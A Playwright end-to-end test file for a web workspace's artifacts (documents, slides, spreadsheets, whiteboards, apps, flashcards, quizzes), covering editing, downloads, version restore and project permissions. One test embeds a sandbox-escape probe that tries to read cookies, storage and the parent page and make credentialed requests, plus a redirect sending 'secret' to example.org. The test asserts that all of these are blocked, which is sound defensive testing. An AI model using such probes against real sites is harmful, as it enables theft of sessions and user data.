import { expect, type Page } from "@playwright/test";
import { readFileSync } from "node:fs";

import { ADMIN, ADMIN_PASSWORD, chooseReasoning, createPerson, finishedAnswer, send, signIn, test } from "./helpers";

// Every kind of artifact is created, changed, closed, opened again, restored and downloaded.

const MARK = "Zebra crossing";
const region = (page: Page, name: string) => page.getByRole("region", { name, exact: true });

interface Kind {
  name: string;
  change: (page: Page) => Promise<void>;
  /** The files to download, and how each begins. */
  files: [item: string | RegExp, begins: string][];
}

const ZIP = "PK";
const KINDS: Kind[] = [
  {
    name: "Document",
    change: async (page) => {
      const text = page.getByRole("textbox", { name: "Text of the document" });
      await text.click();
      await page.keyboard.type(MARK);
    },
    files: [[/Word/, ZIP], ["PDF", "%PDF"]],
  },
  {
    name: "Presentation",
    change: async (page) => {
      await page.getByRole("application", { name: "Slide" }).locator('[data-element="text"]').first().dblclick();
      await page.getByLabel("Title of the slide").fill(MARK);
      await page.keyboard.press("Escape");
    },
    files: [[/PowerPoint/, ZIP], ["PDF", "%PDF"]],
  },
  {
    name: "Spreadsheet",
    change: async (page) => {
      const cells = page.locator("canvas[id^=univer-sheet-main]");
      await expect(cells).toBeVisible();
      await expect(page.getByRole("button", { name: "Clean the data" })).toBeEnabled();
      await cells.click({ position: { x: 90, y: 30 } });
      await page.keyboard.type(MARK, { delay: 20 });
      await page.keyboard.press("Enter");
    },
    files: [[/Excel/, ZIP]],
  },
  {
    name: "Whiteboard",
    change: async (page) => {
      const board = page.locator("canvas.interactive");
      await expect(board).toBeVisible();
      await page.getByRole("radio", { name: "Rectangle" }).check({ force: true });
      const { x, y } = (await board.boundingBox())!;
      await page.mouse.move(x + 400, y + 250);
      await page.mouse.down();
      await page.mouse.move(x + 650, y + 380, { steps: 5 });
      await page.mouse.up();
      await page.keyboard.press("Enter");
      await page.keyboard.type(MARK);
      await page.keyboard.press("Escape");
    },
    files: [[/PNG/, "\x89PNG"], [/SVG/, "<svg"], ["PDF", "%PDF"]],
  },
  {
    name: "Dashboard",
    change: async (page) => {
      await page.getByRole("button", { name: "Add", exact: true }).click();
      await page.getByRole("menuitem", { name: "Text" }).click();
      await page.getByRole("textbox", { name: "Text" }).fill(MARK);
    },
    files: [],
  },
  {
    name: "App",
    change: async (page) => {
      await page.getByRole("button", { name: "Code", exact: true }).click();
      await page.getByLabel("Code of the app").fill(`<h1>${MARK}</h1>`);
    },
    files: [[/Web page/, "<meta"]],
  },
];

const LEARNING: Kind[] = [
  {
    name: "Flashcards",
    change: async (page) => {
      await page.getByRole("button", { name: "New card" }).click();
      await page.getByLabel(/^Question of card/).last().fill(MARK);
      await expect(page.getByRole("note")).toContainText("1 not saved yet");
      await page.getByLabel(/^Answer of card/).last().fill("Black and white lines");
      await expect(page.getByRole("note")).toHaveCount(0);
    },
    files: [],
  },
  {
    name: "Quiz",
    change: async (page) => {
      await page.getByRole("button", { name: "New question" }).click();
      await page.getByLabel(/^Question \d+$/).last().fill(MARK);
      await expect(page.getByRole("note")).toContainText("1 not saved yet");
      for (const [index, answer] of ["A road", "A river", "A house", "A ship"].entries()) {
        await page.getByLabel(new RegExp(`^Question \\d+, answer ${index + 1}$`)).last().fill(answer);
      }
      await expect(page.getByRole("note")).toHaveCount(0);
    },
    files: [],
  },
];

async function stored(page: Page): Promise<string> {
  const id = new URL(page.url()).pathname.split("/").pop();
  return JSON.stringify((await (await page.request.get(`/api/artifacts/${id}`)).json()).content);
}

async function saved(page: Page) {
  await expect(page.getByRole("status").getByText("Saved", { exact: true }).or(page.getByText("Saved", { exact: true })).first()).toBeVisible();
}

async function download(page: Page, item: string | RegExp) {
  const waiting = page.waitForEvent("download");
  await page.getByRole("button", { name: "Download", exact: true }).click();
  await page.getByRole("menuitem", { name: item }).click();
  return (await waiting).path();
}

for (const [home, kinds] of [["/artifacts", KINDS], ["/learning", LEARNING]] as const) {
  for (const { name, change, files } of kinds) {
    test(`${name}: create, change, close, open, download and restore`, async ({ page }) => {
      await signIn(page, ADMIN, ADMIN_PASSWORD);
      await expect(page.getByRole("link", { name: "Artifacts" }).first()).toBeVisible();
      await page.goto(home);
      await page.getByRole("button", { name: "New", exact: true }).click();
      await page.getByRole("radio", { name, exact: true }).click();
      await page.getByRole("button", { name: "Start empty" }).click();
      await page.waitForURL(/\/artifacts\/[0-9a-f-]{36}/);
      const title = `${name} ${Date.now().toString(36)}`;
      await page.getByLabel("Title", { exact: true }).fill(title);
      await page.keyboard.press("Enter");

      await change(page);
      await expect.poll(() => stored(page)).toContain(MARK);
      await saved(page);

      await page.goto(home);
      await page.getByRole("link", { name: title }).first().click();
      await expect(page.getByLabel("Title", { exact: true })).toHaveValue(title);
      expect(await stored(page)).toContain(MARK);
      for (const [item, begins] of files) {
        // Files made in the browser are known only once the editor is there.
        const path = await download(page, item);
        expect(readFileSync(path, "latin1").slice(0, begins.length)).toBe(begins);
      }

      await page.getByRole("button", { name: "Versions" }).click();
      await page.getByRole("button", { name: /^Version 1/ }).click();
      await page.getByRole("button", { name: "Restore this version" }).click();
      await expect(page.getByText(/Version 1 is back/).first()).toBeVisible();
      expect(await stored(page)).not.toContain(MARK);
      await page.getByRole("button", { name: "Versions" }).click();
      await page.getByRole("button", { name: /^Version 2/ }).click();
      await page.getByRole("button", { name: "Restore this version" }).click();
      await expect(page.getByText(/Version 2 is back/).first()).toBeVisible();
      expect(await stored(page)).toContain(MARK);
    });
  }
}

test("Office files made here can be opened here again", async ({ page }) => {
  await signIn(page, ADMIN, ADMIN_PASSWORD);
  await expect(page.getByRole("link", { name: "Artifacts" }).first()).toBeVisible();
  for (const { name, change, files } of KINDS.slice(0, 3)) {
    await page.goto("/artifacts");
    await page.getByRole("button", { name: "New", exact: true }).click();
    await page.getByRole("radio", { name, exact: true }).click();
    await page.getByRole("button", { name: "Start empty" }).click();
    await page.waitForURL(/\/artifacts\/[0-9a-f-]{36}/);
    await change(page);
    await expect.poll(() => stored(page)).toContain(MARK);
    const buffer = readFileSync(await download(page, files[0]![0]));
    const extension = { Document: "docx", Presentation: "pptx", Spreadsheet: "xlsx" }[name];
    await page.goto("/artifacts");
    await page.locator("input[type=file]").setInputFiles({ name: `Back.${extension}`, mimeType: "application/octet-stream", buffer });
    await page.waitForURL(/\/artifacts\/[0-9a-f-]{36}/);
    await expect(page.getByLabel("Title", { exact: true })).toHaveValue("Back");
    expect(await stored(page)).toContain(MARK);
  }
});

// What an app tries. Each line of its answer is either "blocked" or what it reached.
const PROBE = `<!doctype html><title>Probe</title><button onclick="this.textContent='Pressed'">Press</button><output></output><script>
const limit = (work) => Promise.race([work, new Promise((_, no) => setTimeout(no, 3000))]);
const event = (thing) => limit(new Promise((ok, no) => { thing.onload = thing.onopen = thing.onsuccess = thing.onmessage = () => ok("loaded"); thing.onerror = no; }));
const put = (name, source) => { const one = document.createElement(name); const done = event(one); one.src = source; document.body.append(one); return done; };
const tries = {
  parent: () => parent.document.title,
  address: () => top.location.href,
  cookies: () => document.cookie,
  storage: () => localStorage.length,
  database: () => event(indexedDB.open("x")),
  api: () => fetch("SERVER/api/me", { credentials: "include" }),
  blind: () => fetch("SERVER/api/me", { mode: "no-cors", credentials: "include" }),
  socket: () => event(new WebSocket("SERVER/ws/chat".replace("http", "ws"))),
  picture: () => put("img", "SERVER/favicon.svg"),
  script: () => put("script", "SERVER/app-frame/chart.js"),
  popup: () => { if (!open("SERVER/")) throw 0; },
  leave: () => { top.location = "SERVER/login"; },
  peer: () => new RTCPeerConnection(),
};
(async () => {
  const found = {};
  for (const [name, attempt] of Object.entries(tries)) {
    try { await attempt(); found[name] = "reached"; } catch { found[name] = "blocked"; }
  }
  document.querySelector("output").textContent = JSON.stringify(found);
})();
</script>`;

test("an app reaches nothing outside its frame", async ({ page, problems }) => {
  await signIn(page, ADMIN, ADMIN_PASSWORD);
  await expect(page.getByRole("link", { name: "Artifacts" }).first()).toBeVisible();
  const { origin } = new URL(page.url());
  const make = async (html: string) => {
    const token = (await page.context().cookies()).find((one) => one.name.includes("csrftoken"))!.value;
    const response = await page.request.post("/api/artifacts", {
      data: { kind: "app", title: "Probe", content: { html } },
      headers: { "X-CSRFToken": token, Referer: `${origin}/` },
    });
    expect(response.status()).toBe(201);
    await page.goto(`/artifacts/${(await response.json()).id}`);
  };
  await make(PROBE.replaceAll("SERVER", origin));
  const address = page.url();
  const app = page.frameLocator('iframe[title="Probe"]');
  await expect(app.locator("output")).not.toBeEmpty();
  const found = JSON.parse((await app.locator("output").textContent())!) as Record<string, string>;
  expect(Object.keys(found)).toHaveLength(13);
  expect(Object.values(found).filter((one) => one !== "blocked"), JSON.stringify(found)).toEqual([]);
  await app.getByRole("button", { name: "Press" }).click();
  await expect(app.getByRole("button", { name: "Pressed" })).toBeVisible();
  expect(page.url()).toBe(address);
  await expect(page.getByText(/The app reported an error/)).toBeVisible();

  // It cannot take what was typed into it to another address either.
  await make('<script>location = "https://example.org/?typed=secret"</script>');
  await expect.poll(() => page.frames().some((one) => one.url().startsWith("chrome-error:"))).toBe(true);
  // The browser reports each blocked attempt, and here that is what should happen.
  expect(problems.every((one) => one.startsWith("Console:") || one.startsWith("Outside request: https://example.org"))).toBe(true);
  problems.length = 0;
});

test("members open an artifact of a project but only those who may change it can", async ({ page: admin, browser, problems }) => {
  test.setTimeout(240_000);
  await signIn(admin, ADMIN, ADMIN_PASSWORD);
  await expect(admin.getByRole("link", { name: "Administration" })).toBeVisible();
  const stamp = Date.now().toString(36);
  const ana = await createPerson(admin, browser, problems, "Ana");
  const ben = await createPerson(admin, browser, problems, `Ben${stamp}`);

  await ana.goto("/projects");
  await ana.getByRole("button", { name: "New project" }).click();
  await ana.getByLabel("Name").fill(`Plans ${stamp}`);
  await ana.getByRole("button", { name: "Create" }).click();
  await expect(ana.getByRole("heading", { name: `Plans ${stamp}` })).toBeVisible();
  const project = ana.url();
  await ana.getByRole("navigation", { name: "Project" }).getByRole("link", { name: "Artifacts" }).click();
  await ana.getByRole("button", { name: "New", exact: true }).click();
  await ana.getByRole("radio", { name: "Document", exact: true }).click();
  await ana.getByRole("button", { name: "Start empty" }).click();
  await ana.waitForURL(/\/artifacts\/[0-9a-f-]{36}/);
  await KINDS[0]!.change(ana);
  await expect.poll(() => stored(ana)).toContain(MARK);

  await ben.goto(ana.url());
  await expect(ben.getByRole("alert")).toBeVisible();
  await ana.getByRole("link", { name: `Plans ${stamp}` }).first().click();
  await ana.goto(`${project}/settings`);
  await ana.getByLabel("Add people or groups").fill(`Ben${stamp}`);
  await ana.getByRole("list", { name: "Matches" }).getByRole("button", { name: `Ben${stamp}` }).click();
  await ana.getByRole("button", { name: "Save members" }).click();
  await expect(ana.getByText("The members were saved.").first()).toBeVisible();

  await ben.reload();
  const text = ben.getByRole("textbox", { name: "Text of the document" });
  await expect(text).toContainText(MARK);
  await expect(ben.getByText("You can look at this, but not change it")).toBeVisible();
  await expect(text).toHaveAttribute("contenteditable", "false");
  await expect(ben.getByRole("button", { name: "AI help" })).toHaveCount(0);
  await ben.getByRole("button", { name: "Versions" }).click();
  await expect(region(ben, "Document")).toBeVisible();
  await expect(ben.getByRole("button", { name: "Keep this version" })).toHaveCount(0);
});

test("learning keeps track of cards and quizzes, and the tutor asks back", async ({ page: admin, browser, problems }) => {
  test.setTimeout(240_000);
  await signIn(admin, ADMIN, ADMIN_PASSWORD);
  await expect(admin.getByRole("link", { name: "Administration" })).toBeVisible();
  const page = await createPerson(admin, browser, problems, "Mia");
  await page.goto("/learning");
  await page.getByRole("button", { name: "New", exact: true }).click();
  await page.getByRole("button", { name: "Start empty" }).click();
  await page.waitForURL(/\/artifacts\//);
  await page.getByRole("button", { name: "New card" }).click();
  await page.getByLabel(/^Question of card/).last().fill("What falls from clouds?");
  await page.getByLabel(/^Answer of card/).last().fill("Rain");
  await saved(page);
  await page.getByRole("button", { name: "Learn", exact: true }).click();
  await page.getByRole("button", { name: "Show the answer" }).click();
  await expect(page.getByRole("group", { name: "Card" })).toContainText("Rain");
  await page.getByRole("button", { name: /^Known/ }).click();
  await expect(page.getByText("Done for now")).toBeVisible();

  await page.goto("/learning");
  await expect(page.getByText("cards and quizzes done")).toBeVisible();
  await page.getByRole("link", { name: "Ask the tutor" }).click();
  await expect(page.getByRole("button", { name: "Tutor" })).toHaveAttribute("aria-pressed", "true");
  await chooseReasoning(page, "Fast");
  await send(page, "Explain in one sentence why it rains.");
  await page.waitForURL(/\/c\//);
  await expect(await finishedAnswer(page)).not.toBeEmpty();
});
